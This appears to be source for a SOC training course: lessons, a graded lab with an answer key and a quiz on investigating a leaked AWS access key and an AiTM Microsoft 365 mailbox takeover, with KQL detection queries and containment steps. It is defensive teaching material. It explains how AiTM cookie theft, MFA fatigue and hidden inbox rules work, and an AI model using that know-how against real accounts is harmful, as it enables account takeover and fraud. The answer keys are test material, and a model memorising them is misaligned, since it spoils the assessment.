<p>Finding types follow the pattern <code>ThreatPurpose:ResourceTypeAffected/ThreatFamilyName.DetectionMechanism!Artifact</code>. Severity is Low (1.0 to 3.9), Medium (4.0 to 6.9) or High (7.0 to 8.9), plus Critical (9.0 to 10.0) for the attack sequence findings that link several signals into one multi-stage attack.</p>
<table>
<tr><th>Finding type</th><th>What it means</th></tr>
<tr><td><code>UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS</code></td><td>Instance-role credentials used from an IP outside AWS.</td></tr>
<tr><td><code>PenTest:IAMUser/KaliLinux</code></td><td>API calls from a Kali Linux machine, recognized by the user agent.</td></tr>
<tr><td><code>Recon:IAMUser/MaliciousIPCaller</code></td><td>Discovery APIs called from an IP on a threat list.</td></tr>
<tr><td><code>Discovery:S3/AnomalousBehavior</code>, <code>Exfiltration:S3/AnomalousBehavior</code></td><td>Unusual listing or reading of S3 for that principal (needs S3 protection).</td></tr>
<tr><td><code>Stealth:IAMUser/CloudTrailLoggingDisabled</code></td><td>A trail was stopped or deleted.</td></tr>
<tr><td><code>Policy:IAMUser/RootCredentialUsage</code></td><td>The root user made API calls.</td></tr>
<tr><td><code>Policy:S3/BucketBlockPublicAccessDisabled</code>, <code>Policy:S3/BucketPublicAccessGranted</code></td><td>A bucket was opened to the public.</td></tr>
<tr><td><code>CryptoCurrency:EC2/BitcoinTool.B!DNS</code></td><td>An instance queried a domain tied to cryptocurrency mining.</td></tr>
</table>
<p>A GuardDuty finding is an alert, not a conclusion. Treat it like any SIEM alert: open CloudTrail and prove or disprove it.</p>

<h4>S3 exposure</h4>
<p>Buckets are private by default. They become public through a bucket policy that allows <code>"Principal": "*"</code>, or through ACLs granting the AllUsers group. <strong>S3 Block Public Access</strong>, set at the account and bucket level, overrides both and is on by default for new buckets. Setting <strong>Object Ownership</strong> to "bucket owner enforced" disables ACLs entirely. In logs, an exposure looks like <code>DeleteBucketPublicAccessBlock</code> or <code>PutBucketPublicAccessBlock</code> with settings set to false, followed by <code>PutBucketPolicy</code>. IAM Access Analyzer and GuardDuty both flag public buckets.</p>

<h4>Prowler: finding the holes before attackers do</h4>
<p><strong>Prowler</strong> is an open-source cloud security posture tool. It runs hundreds of read-only checks against an account and maps them to frameworks such as the CIS AWS Foundations Benchmark. Run with a read-only audit role:</p>
<pre class="data">prowler aws --services iam s3 cloudtrail guardduty
prowler aws --output-formats csv html</pre>
<p>Typical failures you will see at a company like Kestrel: <code>iam_rotate_access_key_90_days</code> (old keys), <code>iam_user_mfa_enabled_console_access</code>, <code>cloudtrail_multi_region_enabled</code>, <code>guardduty_is_enabled</code> in unused regions, and S3 public access checks. Prowler does not detect attacks. It finds the conditions that turn a leaked key into a breach, and the SOC uses it to write the "prevent" half of a cloud ticket.</p>
<div class="callout"><strong>Exam tip:</strong> know which log answers which cloud question. "Who changed the bucket policy" is a CloudTrail management event. "Which files were downloaded" needs S3 data events or S3 server access logs. "What traffic left the instance" is VPC Flow Logs. And in every service model, the customer owns identities, data and logging.</div>
` },
      lab: {
        title: 'Monday queue, then trace the leaked key',
        intro: `<p>Monday 2027-03-01, 12:05 CST. Eight cloud and identity alerts are waiting in the <strong>Monday queue</strong> of the SOC Console. Each ticket shows only what its alert saw; its <strong>Investigate</strong> links open Kestrel Identity Admin, the Kestrel Cloud Console or Kestrel Search, where the rest of the evidence is. Work the seven quicker tickets first. The last one, KST-8108, is a GuardDuty finding for developer Alex Novak's access key: trace that key from its first use to the data it touched, then contain it in the Cloud Console without breaking Alex's own work.</p>
<p>Log times are UTC; Kestrel is UTC-6. The Search button below loads the day's CloudTrail, sign-in and mailbox exports up to 12:05 CST (18:05 UTC). The Cloud Console and Identity Admin open at the same moment, and their clocks only move when you act or advance them.</p>`,
        console: 'w8-queue',
        tools: [
          { id: 'cloud', scenario: 'w08-leak', label: 'Open the Kestrel Cloud Console (Monday)' },
          { id: 'identity', scenario: 'w08-queue', label: 'Open Kestrel Identity Admin (Monday)' }
        ],
        search: { datasets: ['w08-kestrel-cloudtrail-2027-03-01', 'w08-kestrel-cloudtrail-admin-2027-03-01', 'w08-kestrel-signinlogs-2027-03-01', 'w08-kestrel-officeactivity-2027-03-01'], query: 'index=cloud sourcetype=aws:cloudtrail userIdentity.userName=anovak | stats count min(eventTime) AS first max(eventTime) AS last values(sourceIPAddress) AS ips BY userIdentity.accessKeyId', earliest: '03/01/2027:00:00:00', latest: '03/01/2027:18:06:00' },
        steps: [
          { text: 'Read the shift brief and the change calendar below, then scan all eight tickets in the Monday queue. Note which ones share a user or an IP.', min: 5 },
          { text: 'Work KST-8101 and KST-8104 (kdunn) together: in Search, count the spray IP\'s results by ResultType; in Identity Admin, read every kdunn sign-in from 192.0.2.146. Was any push approved? Submit both tickets.', min: 12 },
          { text: 'Work KST-8102 (qlin) and KST-8105 (rfoster) in Identity Admin: open each Dallas sign-in\'s device and authentication details, then read rfoster\'s inbox rule and the sign-in just before it.', min: 11 },
          { text: 'Work KST-8103, KST-8106 and KST-8107 in the Cloud Console: CloudTrail filtered by user, the kestrel-www-assets bucket policy in S3, and adm_jsmith\'s access keys in IAM. Check each against the change calendar.', min: 13 },
          { text: 'Open KST-8108. With the preloaded search or CloudTrail filtered on user anovak, separate anovak\'s keys and find the leaked key\'s first use. Answer tasks 1 to 4.', min: 12 },
          { text: 'Count the leaked key\'s failed calls and its successful GetObject calls on kestrel-portal-uploads, and find the bucket that refused it. Answer tasks 5 to 7 and submit KST-8108.', min: 10 },
          { text: 'Contain: in the Cloud Console IAM page for anovak, deactivate only the leaked key. Advance the clock until the attacker tries again and past Alex\'s 19:30 UTC Terraform run, read both in CloudTrail, and answer tasks 8 and 9.', min: 8 }
        ],
        files: [
          { name: 'kestrel-cloudtrail-2027-03-01.json', path: 'data/labs/w08/kestrel-cloudtrail-2027-03-01.json', note: 'kestrel-mgmt-trail export for the whole day, 286 records, one record per line, UTC.' },
          { name: 'kestrel-cloudtrail-admin-2027-03-01.json', path: 'data/labs/w08/kestrel-cloudtrail-admin-2027-03-01.json', note: 'CloudTrail records for svc_audit_ro and adm_jsmith pulled for the queue, 83 records, UTC.' },
          { name: 'kestrel-signinlogs-2027-03-01.csv', path: 'data/labs/w08/kestrel-signinlogs-2027-03-01.csv', note: 'SigninLogs export to 18:05 UTC, 225 rows.' },
          { name: 'kestrel-officeactivity-2027-03-01.csv', path: 'data/labs/w08/kestrel-officeactivity-2027-03-01.csv', note: 'OfficeActivity (Unified Audit Log) export to 18:05 UTC, 56 rows.' }
        ],
        data: `<h4>Shift brief (night shift, 06:55 CST)</h4>
<pre class="data">Quiet night. The MDR provider auto-closed 23 blocked scans. GuardDuty is enabled
in us-east-2 only. The weekly Prowler posture scan runs at 08:00 CST as usual.</pre>
<h4>Change calendar, Monday 2027-03-01</h4>
<table>
<tr><th>Change</th><th>Window (CST)</th><th>Description</th><th>Owner</th></tr>
<tr><td>STD-014</td><td>Mondays 08:00</td><td>Standard change: weekly Prowler posture scan from KST-VSCAN-01 with read-only IAM user svc_audit_ro.</td><td>jsmith</td></tr>
<tr><td>CHG-2306</td><td>09:30-11:00</td><td>Finish rotating adm_jsmith's AWS access keys: delete the 2025 key flagged by the posture scan. The June 2026 key used by the inventory script stays.</td><td>jsmith</td></tr>
<tr><td>REQ-5620</td><td>Today</td><td>Marketing request: publish the 2027 pump catalog PDFs on www.kestrelmfg.example from the kestrel-www-assets bucket.</td><td>jsmith</td></tr>
</table>
<h4>Known good</h4>
<table>
<tr><th>Item</th><th>Value</th></tr>
<tr><td>Kestrel office egress</td><td>203.0.113.5</td></tr>
<tr><td>Portal servers (S3 through VPC endpoint)</td><td>10.100.12.41, 10.100.12.42, role kestrel-portal-app-role</td></tr>
<tr><td>Alex Novak's normal tools</td><td>AWS console (Edge on Windows) and Terraform on Windows; his next Terraform plan runs at about 19:30 UTC</td></tr>
</table>`,
        tasks: [
          { q: 'Which access key ID did the attacker use?', accept: ['AKIA4KSTQ5ZMH6XUB2DE'], hint: 'List anovak\'s access key IDs with the source IPs that used each one (the preloaded search does it). Only one is ever used from outside 203.0.113.5.', explain: 'AKIA4KSTQ5ZMH6XUB2DE is used only from 203.0.113.56 and 203.0.113.55. AKIA4KSTN3VQ7RJ2WPLA is Alex\'s Terraform key, used only from the office egress 203.0.113.5. The ASIA key is his MFA console session.' },
          { q: 'At what UTC time (HH:MM:SS) was the leaked key first used from outside Kestrel?', accept: ['17:03:41', '17:03:41z', '2027-03-01t17:03:41z', '2027-03-01 17:03:41'], hint: 'Filter on the leaked key and sort oldest first (in Search: | sort 0 _time). The GuardDuty finding starts later than the real first use.', explain: 'The first record for the leaked key is at 17:03:41Z (11:03:41 CST), a GetCallerIdentity from 203.0.113.56 with a Boto3 user agent: an automated validator testing keys found in public code. GuardDuty\'s eventFirstSeen (17:21:08) is only the first Kali call, so the exposure window starts 18 minutes earlier than the alert suggests.' },
          { q: 'Which API call did the leaked key make first?', accept: ['GetCallerIdentity', 'sts:GetCallerIdentity', 'sts.getcalleridentity', 'get-caller-identity'], hint: 'It needs no permissions at all.', explain: 'GetCallerIdentity tells the caller which account and identity a key belongs to. It cannot be denied by IAM policy, which makes it the standard first move with a found key.' },
          { q: 'What source IP did the hands-on attacker use for discovery and downloads?', accept: ['203.0.113.55'], hint: 'List the leaked key\'s source IPs with their userAgent values. One aws-cli user agent names a Kali distribution.', explain: '203.0.113.55 made every call after 17:21:08, with an aws-cli user agent containing md/distrib#kali.2024. That is the operator. 203.0.113.56 only validated the key.' },
          { q: 'How many calls made with the leaked key failed (have an errorCode)?', accept: ['7', 'seven'], hint: 'Count the leaked key\'s records that have an errorCode (in Search, add errorCode=*). EC2 uses a different error code from IAM and S3.', explain: 'Seven failures: ListUsers and ListRoles (AccessDenied), ListObjects and GetObject on kestrel-terraform-state (AccessDenied), RunInstances (Client.UnauthorizedOperation), CreateUser for backup-svc (AccessDenied) and StopLogging on kestrel-mgmt-trail (AccessDenied). Together they show the attacker tried to discover IAM, steal Terraform state, launch compute, create a backdoor user and blind CloudTrail.' },
          { q: 'How many objects did the attacker successfully download from kestrel-portal-uploads?', accept: ['37', 'thirty-seven', 'thirty seven'], hint: 'Count GetObject records with the leaked key, bucketName kestrel-portal-uploads and no errorCode. Ignore the portal role\'s GetObject calls.', explain: '37 successful GetObject data events between 17:30:02 and 17:43:20 UTC, all distinct objects under rfq/, drawings/ and invoices/, about 54.6 MB in total (sum of bytesTransferredOut). These are customer documents, so the ticket must go to the CISO for a notification decision.' },
          { q: 'Which S3 bucket refused the attacker even though anovak\'s own policy allows access to it?', accept: ['kestrel-terraform-state', 'arn:aws:s3:::kestrel-terraform-state'], hint: 'Alex\'s Terraform key reads and writes this bucket successfully from the office at 15:40. Then open the bucket\'s policy in the Cloud Console\'s S3 view.', explain: 'kestrel-terraform-state returned AccessDenied to the attacker at 17:46:12 and 17:46:40 while the same user\'s Terraform key read it at 15:40 from 203.0.113.5. The difference is the bucket policy\'s explicit Deny for requests not from 203.0.113.5. Terraform state files often contain secrets, so that one condition kept the incident from getting much worse.' },
          { q: 'Deactivate the leaked key in the Cloud Console, then advance the clock until the attacker tries again. What errorCode does that attempt return?', accept: ['InvalidClientTokenId', 'invalid client token id'], hint: 'CloudTrail filtered on the operator\'s source IP from task 4, after 18:05 UTC. The attacker comes back within the hour.', explain: 'The operator came back at 18:41 UTC (and again at 20:16). With the key Inactive the call fails with InvalidClientTokenId: AWS no longer accepts the credential. Your own UpdateAccessKey is in CloudTrail too, made by the kestrel-soc-responder role. Had the key stayed active, those visits would have downloaded more invoices and drawings. Deactivation is reversible; delete the key only after Alex confirms nothing else uses it.' },
          { q: 'Advance past 19:35 UTC. Alex\'s Terraform plan runs from the office. Which access key ID signed those calls?', accept: ['AKIA4KSTN3VQ7RJ2WPLA'], hint: 'CloudTrail filtered on user anovak after 19:30 UTC. If the calls show InvalidClientTokenId, you turned off the wrong key: activate it again.', explain: 'AKIA4KSTN3VQ7RJ2WPLA, Alex\'s Terraform key, kept working because only the leaked key was deactivated. Turning off both keys "to be safe" would have broken the portal team\'s deployments; leaving the leaked one on would have left the attacker in. Pivoting on the key, not the user, is what lets you do both jobs.' }
        ]
      },
      check: { questions: [
        { q: 'A CloudTrail record shows userIdentity.accessKeyId ASIA4KSTK6YDM3RW7NUF on a GetObject call. What does the ASIA prefix tell the analyst?', options: ['The call was made from the AWS console by a user who signed in without MFA', 'It is a long-term access key belonging to an IAM user, valid until someone disables it', 'It is temporary STS credentials, for example from an assumed role or instance profile', 'It belongs to the account root user and bypasses every IAM policy'], answer: 2, explain: 'ASIA keys are temporary credentials issued by AWS STS, for assumed roles, instance profiles and console or federated sessions. AKIA is the long-term IAM user key that lasts until someone disables it.' },
        { q: 'Kestrel moves a reporting database from an EC2 instance to a managed database service. Which responsibility moves from Kestrel to AWS?', options: ['Patching the database server\'s operating system', 'Enabling CloudTrail', 'Protecting the access keys of the developers', 'Deciding who has access to the data'], answer: 0, explain: 'With a managed (PaaS) service, the provider patches the underlying operating system. Identity, data access and logging stay with the customer in every model.' },
        { q: 'An analyst needs to know exactly which files were read from an S3 bucket last Tuesday. CloudTrail is on with default settings. What is the most likely problem?', options: ['Event history keeps only 24 hours of events, so last Tuesday\'s records have already aged out', 'S3 is a global service, so GetObject calls are logged only in us-east-1', 'CloudTrail does not record any S3 calls, so a separate S3 access log is the only source', 'GetObject is a data event, which CloudTrail does not record unless data events were enabled'], answer: 3, explain: 'By default CloudTrail records management events only. GetObject is a data event and must be enabled on a trail beforehand. Bucket policy changes would still be visible because they are management events.' },
        { q: 'An analyst filters CloudTrail on awsRegion = us-east-2 and finds no CreateUser events, but IAM shows a new user was created yesterday. Why?', options: ['IAM events are not logged', 'IAM is global and its events are recorded in us-east-1', 'The user was created by the root account, which is never logged', 'CreateUser is a data event'], answer: 1, explain: 'IAM is a global service and CloudTrail records its events with awsRegion us-east-1. Region filters hide them, which is why investigations should search all regions.' },
        { q: 'A key leaked to a public repository at 09:00. The first CloudTrail call from an unknown IP at 09:06 is sts:GetCallerIdentity. Why do attackers start with this call?', options: ['It confirms the key works and reveals the account and identity, and no IAM policy can deny it', 'It disables MFA on the user so the attacker can sign in to the console with the key', 'It swaps the long-term key for temporary credentials whose later calls CloudTrail does not log', 'It lists every IAM user and policy so the attacker can plan privilege escalation'], answer: 0, explain: 'GetCallerIdentity returns the account ID, user ARN and user ID. It requires no permissions, so every valid key can call it. It is a validation step, not an attack by itself, but from an unknown IP it is a strong early signal.' },
        { q: 'Which CloudTrail event should be treated as P1 on sight, regardless of who made it?', options: ['DescribeInstances', 'GetBucketLocation', 'StopLogging', 'ListBuckets'], answer: 2, explain: 'StopLogging turns off a trail, which blinds the SOC. It is defense impairment (T1685.002 Disable or Modify Cloud Log) and must be confirmed with the account owner immediately. The others are routine read-only calls.' },
        { q: 'A GuardDuty finding of type UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS fires for the portal role. What has most likely happened?', options: ['A developer signed in to the AWS console from home without completing the MFA prompt first', 'Temporary credentials from the portal instance\'s role are being used from an IP outside AWS', 'An S3 bucket used by the portal was made public through a new bucket policy', 'The portal instance is querying a domain associated with cryptocurrency mining'], answer: 1, explain: 'Instance profile credentials should only be used from the instance. Use from outside AWS suggests theft, often through server-side request forgery (SSRF) against the instance metadata service or a compromised host.' },
        { q: 'In a confirmed leaked-key incident, which containment step should come FIRST?', options: ['Open a ticket with AWS Support and wait', 'Rotate the root user\'s password', 'Delete the IAM user and all of its resources', 'Set the leaked access key to Inactive'], answer: 3, explain: 'Deactivating the key stops the attacker immediately and is reversible if the owner\'s workflow breaks. Deleting the user can destroy evidence and break production; you then delete the key, issue a new one and hunt for persistence.' },
        { q: 'A CloudTrail record for PutBucketPolicy contains a statement with "Effect": "Allow", "Principal": "*", "Action": "s3:GetObject". What has the caller done?', options: ['Enabled server-side encryption for every object written to the bucket', 'Turned on S3 data events', 'Restricted reads to principals in the same account, since * means every IAM user in it', 'Allowed anyone on the internet to read objects, unless Block Public Access prevents it'], answer: 3, explain: 'Principal "*" means everyone, including anonymous users. If Block Public Access is on, S3 rejects such a policy, which is why attackers often call DeleteBucketPublicAccessBlock first.' },
        { q: 'What is Prowler\'s main role in a SOC\'s cloud work?', options: ['Scanning cloud configuration for weaknesses such as old keys, missing MFA and disabled logging', 'Collecting memory images from EC2 instances', 'Blocking malicious IPs at the VPC edge with automatically updated network ACLs', 'Real-time detection of attacker API calls by streaming CloudTrail into a rules engine'], answer: 0, explain: 'Prowler is a posture assessment tool. It runs read-only checks mapped to benchmarks such as CIS and reports misconfigurations. It does not detect live attacks; that is CloudTrail, GuardDuty and the SIEM.' }
      ] },
      submit: {
        prompt: 'Write the leaked-key section of a cloud incident ticket: the key ID and owner, the exposure window (first outside use to the last attacker call, in UTC and CST), the attacker IPs and what each one did, what succeeded and what was denied, the data accessed with counts, and three containment steps in the order you would take them.',
        minWords: 200,
        rubric: ['Separates the leaked key from the legitimate key and session, with evidence', 'Exposure window and IPs are correct and in both UTC and CST', 'Data access is quantified (objects, bucket, size) and successes are separated from denials', 'Containment steps are ordered and specific (deactivate key, hunt for persistence, rotate and fix)']
      }
    },
    {
      n: 2,
      title: 'Microsoft 365 and Entra ID',
      summary: 'Investigate an adversary-in-the-middle mailbox takeover in Kestrel Identity Admin and Search, and contain it in the right order.',
      learn: { html: `
<p>Kestrel's email, Teams and SharePoint live in Microsoft 365, and every employee signs in through <strong>Microsoft Entra ID</strong> (formerly Azure AD), tenant <code>kestrelmfg.onmicrosoft.com</code>. For most attackers, a Microsoft 365 mailbox is worth more than a laptop: it holds vendor conversations, invoices and password reset emails. Business email compromise (BEC), where an attacker uses a real mailbox to redirect payments, causes larger losses than ransomware at many companies. Today you learn the identity logs, the attacks that beat basic MFA, and the KQL to find them in Microsoft Sentinel.</p>

<h4>The log sources</h4>
<table>
<tr><th>Sentinel table</th><th>What it records</th><th>Questions it answers</th></tr>
<tr><td><code>SigninLogs</code></td><td>Interactive sign-ins to Entra ID: a person typing a password, approving MFA, or opening an app.</td><td>Who signed in, from where, with what device, did MFA and Conditional Access pass?</td></tr>
<tr><td><code>AADNonInteractiveUserSignInLogs</code></td><td>Sign-ins done by a client on the user's behalf, such as token refreshes.</td><td>Is a stolen token being used quietly from a new IP?</td></tr>
<tr><td><code>AuditLogs</code></td><td>Directory changes: users, groups, MFA methods, app registrations and consents.</td><td>Who added an MFA method or granted an app access?</td></tr>
<tr><td><code>OfficeActivity</code></td><td>The Microsoft 365 Unified Audit Log (UAL) for Exchange, SharePoint and OneDrive.</td><td>Who created an inbox rule, read mail, sent mail, downloaded files?</td></tr>
</table>
<p>Entra ID keeps sign-in logs for a limited time (30 days with P1 or P2 licenses), so Kestrel streams them to Sentinel for long-term search. The UAL can also be searched outside Sentinel in Microsoft Purview, or with Exchange Online PowerShell:</p>
<pre class="data">Search-UnifiedAuditLog -StartDate 2027-03-02 -EndDate 2027-03-03 -UserIds mreyes@kestrelmfg.example -Operations New-InboxRule,Set-InboxRule,UpdateInboxRules</pre>

<h4>Reading a sign-in record</h4>
<table>
<tr><th>Field</th><th>Meaning</th></tr>
<tr><td><code>ResultType</code></td><td>Status code. <code>0</code> is success. Anything else is a failure or an interruption.</td></tr>
<tr><td><code>ConditionalAccessStatus</code></td><td><code>success</code> (policies applied and passed), <code>failure</code> (a policy blocked it) or <code>notApplied</code> (no policy applied, or sign-in failed before evaluation).</td></tr>
<tr><td><code>AuthenticationRequirement</code></td><td><code>singleFactorAuthentication</code> or <code>multiFactorAuthentication</code>: what the policy required.</td></tr>
<tr><td><code>AuthenticationDetails</code></td><td>An array of steps: the method (Password, Mobile app notification, FIDO2 security key) and a result detail such as "MFA successfully completed" or "MFA requirement satisfied by claim in the token".</td></tr>
<tr><td><code>DeviceDetail</code></td><td><code>deviceId</code>, <code>displayName</code>, <code>operatingSystem</code>, <code>browser</code>, <code>isCompliant</code>, <code>isManaged</code>. A Kestrel laptop has a device ID and is compliant. An attacker's machine is blank.</td></tr>
<tr><td><code>LocationDetails</code>, <code>IPAddress</code></td><td>City, state and country from IP geolocation, plus the IP itself.</td></tr>
<tr><td><code>AppDisplayName</code>, <code>ClientAppUsed</code></td><td>Which app was opened, and whether it was a browser, a desktop client, or legacy authentication (IMAP, POP, SMTP) that cannot do MFA.</td></tr>
<tr><td><code>RiskLevelDuringSignIn</code></td><td>Entra ID Protection's risk score for this sign-in (requires P2).</td></tr>
</table>
<p>Result codes you will meet constantly:</p>
<table>
<tr><th>ResultType</th><th>Meaning</th><th>Analyst reading</th></tr>
<tr><td>0</td><td>Success</td><td>A token was issued.</td></tr>
<tr><td>50126</td><td>Invalid username or password</td><td>Typos, or spraying if spread across many accounts.</td></tr>
<tr><td>50074</td><td>Strong authentication is required</td><td>The password was correct and MFA was demanded. From an unknown IP, the password is compromised.</td></tr>
<tr><td>500121</td><td>Authentication failed during strong authentication request</td><td>MFA was not completed: denied, timed out or failed.</td></tr>
<tr><td>50140</td><td>"Keep me signed in" interrupt</td><td>Normal noise.</td></tr>
<tr><td>53003</td><td>Blocked by Conditional Access</td><td>A policy worked. Check whether it was an attacker or a user on a personal device.</td></tr>
</table>

<h4>Adversary-in-the-middle phishing and token theft</h4>
<div class="lesson-video" data-video="w08d2-cloud-identity"></div>
<p>In <strong>adversary-in-the-middle (AiTM)</strong> phishing, the link in the email opens a reverse proxy, built with phishing kits such as Evilginx, that sits between the victim and the real Microsoft sign-in page. The victim sees the genuine page, with the company branding, because the proxy fetches it live. They type their password, approve the push on their phone, and land in their real mailbox. Meanwhile the proxy captured the password and, more importantly, the <strong>session cookie</strong> Microsoft issued after MFA. The attacker imports that cookie into their own browser and is signed in without needing the password or MFA again.</p>
<p>That is why push, SMS and code-based MFA do not stop AiTM: the victim completes MFA for the attacker. <strong>Phishing-resistant</strong> methods, FIDO2 security keys, passkeys, Windows Hello for Business and certificate-based authentication, bind the sign-in to the real site's origin, so a proxy on a different domain cannot complete it. Conditional Access that requires a compliant or hybrid-joined device also defeats a replayed cookie from the attacker's machine.</p>
<p>What AiTM looks like in <code>SigninLogs</code>:</p>
<ol>
<li>A sign-in from an IP the user never uses, often a hosting provider, with <code>ResultType</code> 50074 and then 0. MFA shows "MFA successfully completed" because the real user really did approve it. There is no device ID. The user agent usually matches the victim's own browser, because the proxy passes it through.</li>
<li>Minutes later, a second IP signs in with authentication detail "MFA requirement satisfied by claim in the token". No password, no MFA prompt: the cookie is being replayed. The user agent often changes here.</li>
<li>Then the post-compromise steps, usually within the hour.</li>
</ol>
<p>ATT&amp;CK: T1557 Adversary-in-the-Middle and T1539 Steal Web Session Cookie for the theft, T1550.004 Use Alternate Authentication Material: Web Session Cookie for the replay.</p>

<h4>MFA fatigue</h4>
<p><strong>MFA fatigue</strong> (T1621 Multi-Factor Authentication Request Generation) is cruder: the attacker already has the password and sends push request after push request, often late at night, hoping the user taps Approve to make it stop. The log pattern is one 50074 (correct password), then a run of 500121 with "MFA denied; user declined the authentication", all from one unfamiliar IP. Even if every push was denied, the password is known to the attacker. The response is a password reset, a conversation with the user, and a check for the same IP against other accounts. Number matching in Microsoft Authenticator, where the user must type a number shown on the sign-in screen, makes fatigue attacks much harder.</p>

<h4>What attackers do inside the mailbox</h4>
<table>
<tr><th>Action</th><th>Where it appears</th><th>ATT&amp;CK</th></tr>
<tr><td>Inbox rule that moves or deletes replies containing "invoice", "payment" or "wire", so the real user never sees the vendor's confused response</td><td><code>OfficeActivity</code> Operation <code>New-InboxRule</code> or <code>Set-InboxRule</code> (RecordType ExchangeAdmin) when made through Outlook on the web or PowerShell; <code>UpdateInboxRules</code> when made from the Outlook desktop client</td><td>T1564.008 Email Hiding Rules</td></tr>
<tr><td>Rule that forwards copies to an outside address</td><td>Same operations, with <code>ForwardTo</code> or <code>RedirectTo</code> parameters</td><td>T1114.003 Email Forwarding Rule</td></tr>
<tr><td>Reading mail</td><td><code>MailItemsAccessed</code> (E5 or Audit Premium)</td><td>T1114.002 Remote Email Collection</td></tr>
<tr><td>Registering their own MFA method</td><td><code>AuditLogs</code> "User registered security info"</td><td>T1098.005 Device Registration</td></tr>
<tr><td>Consenting to a malicious OAuth app</td><td><code>AuditLogs</code> "Consent to application"</td><td>T1528 Steal Application Access Token</td></tr>
<tr><td>Sending fraudulent invoices or internal phishing</td><td><code>OfficeActivity</code> <code>Send</code></td><td>T1534 Internal Spearphishing</td></tr>
</table>
<p>Malicious inbox rules have a recognizable look: a name of one or two punctuation characters (".", ",,", ";;"), a <code>MoveToFolder</code> of RSS Feeds, Conversation History or Archive (folders nobody checks), <code>MarkAsRead</code> True, <code>StopProcessingRules</code> True, and finance keywords.</p>
<p><strong>OAuth consent grants.</strong> When a user clicks Accept on an app's permission prompt, Entra ID creates a service principal for the app and a delegated permission grant. If the app asked for <code>Mail.ReadWrite</code>, <code>Mail.Send</code> and <code>offline_access</code>, it can read and send the user's mail with a refresh token for as long as the grant exists, <em>even after the password is reset</em>. Look for "Consent to application" with <code>IsAdminConsent</code> False, an unverified publisher, and mail scopes. Prevent it by restricting user consent to verified publishers and low-risk permissions, with an admin consent workflow for everything else.</p>

<h4>Sentinel KQL for identity investigations</h4>
<p>Kusto Query Language (KQL) reads top to bottom: start with a table and pipe (<code>|</code>) it through operators.</p>
<table>
<tr><th>Operator</th><th>Does</th></tr>
<tr><td><code>where</code></td><td>Filters rows. <code>==</code> is case-sensitive, <code>=~</code> is not. <code>has</code> matches whole terms and is faster than <code>contains</code>.</td></tr>
<tr><td><code>project</code></td><td>Chooses and orders columns.</td></tr>
<tr><td><code>extend</code></td><td>Adds a calculated column, such as pulling a field out of a dynamic (JSON) column.</td></tr>
<tr><td><code>summarize</code></td><td>Aggregates: <code>count()</code>, <code>dcount()</code>, <code>make_set()</code>, <code>min()</code>, <code>max()</code> by one or more columns.</td></tr>
<tr><td><code>bin()</code></td><td>Rounds time into buckets, for example <code>bin(TimeGenerated, 1h)</code>.</td></tr>
<tr><td><code>join</code></td><td>Combines two tables on matching columns. The default kind is <code>innerunique</code>; say <code>kind=inner</code> when you mean it.</td></tr>
<tr><td><code>mv-expand</code>, <code>parse_json()</code></td><td>Turns an array into rows, and a JSON string into a dynamic value.</td></tr>
</table>
<p>One user's sign-ins, newest last, with the fields that matter:</p>
<pre class="data">SigninLogs
| where TimeGenerated &gt; ago(7d)
| where UserPrincipalName =~ "mreyes@kestrelmfg.example"
| extend City = tostring(LocationDetails.city), Compliant = tostring(DeviceDetail.isCompliant)
| project TimeGenerated, IPAddress, City, AppDisplayName, ResultType, ConditionalAccessStatus, AuthenticationRequirement, Compliant, UserAgent
| order by TimeGenerated asc</pre>
<p>MFA fatigue detection: five or more declined MFA requests for one user in an hour.</p>
<pre class="data">SigninLogs
| where ResultType == 500121
| summarize Denied = count(), IPs = make_set(IPAddress) by UserPrincipalName, bin(TimeGenerated, 1h)
| where Denied &gt;= 5</pre>
<p>Suspicious inbox rules, with the parameters unpacked:</p>
<pre class="data">OfficeActivity
| where Operation in ("New-InboxRule", "Set-InboxRule", "UpdateInboxRules")
| mv-expand P = parse_json(Parameters)
| extend PName = tostring(P.Name), PValue = tostring(P.Value)
| where PName in ("Name", "MoveToFolder", "SubjectOrBodyContainsWords", "ForwardTo", "DeleteMessage")
| project TimeGenerated, UserId, ClientIP, Operation, PName, PValue</pre>
<p>Tie sign-ins to mailbox actions from the same IP. <code>OfficeActivity.ClientIP</code> often carries a port, so strip it first (this simple split works for IPv4 only):</p>
<pre class="data">let SignIns = SigninLogs
| where ResultType == 0
| project SignInTime = TimeGenerated, UserPrincipalName = tolower(UserPrincipalName), IPAddress;
OfficeActivity
| where Operation in ("New-InboxRule", "Set-InboxRule")
| extend IPAddress = tostring(split(ClientIP, ":")[0]), UserPrincipalName = tolower(UserId)
| join kind=inner SignIns on UserPrincipalName, IPAddress
| project TimeGenerated, UserPrincipalName, IPAddress, Operation, SignInTime</pre>
<p>Consents granted by users rather than admins:</p>
<pre class="data">AuditLogs
| where OperationName == "Consent to application"
| extend Who = tostring(InitiatedBy.user.userPrincipalName), App = tostring(TargetResources[0].displayName)
| project TimeGenerated, Who, App, Result, TargetResources</pre>

<h4>Containing a mailbox takeover</h4>
<ol>
<li><strong>Revoke sessions</strong> (Entra portal "Revoke sessions", or <code>Revoke-MgUserSignInSession</code>) so stolen cookies and refresh tokens stop working. A password reset alone does not end an existing session.</li>
<li>Reset the password and remove any MFA method the user did not register.</li>
<li>Delete the malicious inbox rules and any forwarding.</li>
<li>Remove the OAuth app's consent and, if it is malicious, disable the service principal tenant-wide.</li>
<li>Find what was sent: message trace for the attacker's <code>Send</code> events, and warn the recipients, especially vendors and finance.</li>
<li>Prevent: phishing-resistant MFA for high-risk roles, compliant-device Conditional Access, user consent restrictions, and an alert on the inbox rule pattern above.</li>
</ol>
<div class="callout"><strong>Exam tip:</strong> if a scenario says the user approved MFA and the attacker still got in from another IP, the answer is session or token theft (AiTM), and the fix is phishing-resistant MFA plus session revocation, not "enable MFA." If the user received many unexpected push prompts, it is MFA fatigue, and the password is already compromised.</div>
` },
      lab: {
        title: 'Investigate and contain an AiTM mailbox takeover',
        intro: `<p>Tuesday 2027-03-02, 11:40 CST. A vendor, Pump Parts Supply, calls Accounts Payable: they received an email from Maria Reyes (<code>mreyes</code>, Purchasing) asking them to update the bank account for all future invoices, and their reply asking for confirmation was never answered. Maria says she never sent it. At 09:12 CST she did open a "Shared document: Q2 pricing review" email and signed in to what looked like Microsoft 365. You have one day of Sentinel exports: sign-ins, mailbox activity and directory audit events. All times are UTC.</p>
